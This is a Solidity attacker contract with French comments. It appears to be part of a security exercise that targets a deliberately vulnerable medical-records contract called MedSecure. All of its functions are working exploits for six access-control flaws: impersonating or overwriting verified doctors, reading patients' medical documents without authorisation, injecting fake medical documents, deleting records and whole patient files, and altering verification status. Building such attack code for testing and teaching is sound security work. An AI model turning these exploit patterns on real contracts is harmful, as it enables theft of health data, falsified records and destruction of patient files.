// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import {MedSecure} from "./MedSecure_vulnerable.sol";


/// @dev   
contract MedSecure_Attaquant {
    /// @notice Adresse du contrat MedSecure ciblé (vulnérable ou sécurisé).
    address public immutable cible;
    /// @notice true si la cible est MedSecure_Securise (certaines signatures diffèrent).
    bool public immutable cibleSecurisee;
    /// @notice Compte (EOA) qui pilote l'attaque.
    address public immutable operateur;

    /// @notice Journal de chaque attaque réussie (visible dans les traces forge test -vvvv).
    event AttaqueReussie(string faille, string detail);

    error NonOperateur();

    modifier seulementOperateur() {
        if (msg.sender != operateur) revert NonOperateur();
        _;
    }

    constructor(address _cible, bool _cibleSecurisee) {
        cible = _cible;
        cibleSecurisee = _cibleSecurisee;
        operateur = msg.sender;
    }


    /// @dev 
    function _appel(bytes memory data) internal returns (bytes memory) {
        (bool ok, bytes memory ret) = cible.call(data);
        if (!ok) {
            assembly {
                revert(add(ret, 32), mload(ret))
            }
        }
        return ret;
    }

    // =====================================================================
    //  F1 — Contrôle d'accès : enregistrement des acteurs (lignes 52-59)
    // =====================================================================

    /// @notice F1 (a) — L'attaquant s'auto-enregistre comme professionnel de santé.
    /// @dev    enregistrerActeur n'a aucun contrôle d'accès et force estVerifie = true :
    ///         le contrat d'attaque devient instantanément un « Médecin vérifié ».
    function attaqueF1_UsurperRole(string calldata faux_nom, uint8 role) external seulementOperateur {
        _appel(abi.encodeWithSignature("enregistrerActeur(address,string,uint8)", address(this), faux_nom, role));
        emit AttaqueReussie("F1", "Auto-enregistrement comme professionnel verifie");
    }

    /// @notice F1 (b) — L'attaquant écrase la fiche d'un VRAI médecin (nom, rôle, vérification).
    /// @dev    Le mapping acteurs[compte] est réécrit sans vérifier qu'il existe déjà.
    function attaqueF1_EcraserActeur(address victime, string calldata nouveau_nom, uint8 nouveau_role)
        external
        seulementOperateur
    {
        _appel(abi.encodeWithSignature("enregistrerActeur(address,string,uint8)", victime, nouveau_nom, nouveau_role));
        emit AttaqueReussie("F1", "Fiche d'un professionnel legitime ecrasee");
    }

    // =====================================================================
    //  F2 — Accès public aux documents (lignes 35 et 104-106)
    // =====================================================================

    /// @notice F2 (a) — Lecture de TOUS les documents médicaux d'un patient sans autorisation.
    /// @return nbDocuments    nombre de documents récupérés
    /// @return titre0         titre du premier document
    /// @return contenu0       contenu médical (en clair) du premier document
    function attaqueF2_LireDocuments(address patient)
        external
        seulementOperateur
        returns (uint256 nbDocuments, string memory titre0, string memory contenu0)
    {
        bytes memory ret = _appel(abi.encodeWithSignature("lireDocuments(address)", patient));
        if (!cibleSecurisee) {
            MedSecure.Document[] memory docs = abi.decode(ret, (MedSecure.Document[]));
            nbDocuments = docs.length;
            if (nbDocuments > 0) {
                titre0 = docs[0].titre;
                contenu0 = docs[0].contenu;
            }
            emit AttaqueReussie("F2", "Documents medicaux lus sans autorisation");
        }
    }

    /// @notice F2 (b) — Le getter automatique dossiers(address) (mapping public) divulgue
    ///         le nom du patient et son adresse propriétaire à n'importe qui.
    function attaqueF2_LireMetadonnees(address patient)
        external
        seulementOperateur
        returns (string memory nomPatient, address proprietaire)
    {
        bytes memory ret = _appel(abi.encodeWithSignature("dossiers(address)", patient));
        (nomPatient, proprietaire) = abi.decode(ret, (string, address));
        emit AttaqueReussie("F2", "Metadonnees du dossier lues via le getter public");
    }

    // =====================================================================
    //  F3 — Ajout non autorisé de documents (lignes 93-102)
    // =====================================================================

    /// @notice F3 — Injection d'un faux résultat / d'une fausse ordonnance dans le dossier
    ///         d'un patient, sans être professionnel, vérifié ni autorisé par le patient.
    function attaqueF3_InjecterFauxDocument(address patient, string calldata titre, string calldata contenu)
        external
        seulementOperateur
    {
        if (cibleSecurisee) {
            // Version sécurisée : ajouterDocument(patient, typeDocument, uriChiffre, hashContenu)
            _appel(
                abi.encodeWithSignature(
                    "ajouterDocument(address,uint8,string,bytes32)", patient, uint8(1), contenu, sha256(bytes(contenu))
                )
            );
        } else {
            _appel(abi.encodeWithSignature("ajouterDocument(address,string,string)", patient, titre, contenu));
        }
        emit AttaqueReussie("F3", "Faux document medical injecte");
    }
    // =====================================================================
    //  F4 — Suppression de documents (lignes 108-110)
    // =====================================================================

    /// @notice F4 — Effacement d'un document médical déjà déposé (preuve médicale détruite).
    /// @dev    delete remet l'élément à zéro mais laisse un « trou » : la longueur du tableau
    ///         ne change pas, le titre, le contenu et l'auteur deviennent vides.
    function attaqueF4_SupprimerDocument(address patient, uint256 index) external seulementOperateur {
        _appel(abi.encodeWithSignature("supprimerDocument(address,uint256)", patient, index));
        emit AttaqueReussie("F4", "Document medical efface");
    }

    // =====================================================================
    //  F5 — Suppression de dossiers (lignes 120-122)
    // =====================================================================

    /// @notice F5 — Effacement complet du dossier d'un patient (nom, propriétaire, documents,
    ///         liste d'autorisations). Le mapping accesAutorise n'est PAS effacé par delete.
    function attaqueF5_SupprimerDossier(address patient) external seulementOperateur {
        _appel(abi.encodeWithSignature("supprimerDossier(address)", patient));
        emit AttaqueReussie("F5", "Dossier patient efface");
    }

    // =====================================================================
    //  F6 — Modification des vérifications sans contrôle (lignes 61-63)
    // =====================================================================

    /// @notice F6 — Dé-vérifie un vrai médecin (déni de service) ou vérifie un complice.
    function attaqueF6_ModifierVerification(address compte, bool statut) external seulementOperateur {
        _appel(abi.encodeWithSignature("modifierVerification(address,bool)", compte, statut));
        emit AttaqueReussie("F6", "Statut de verification modifie");
    }

}

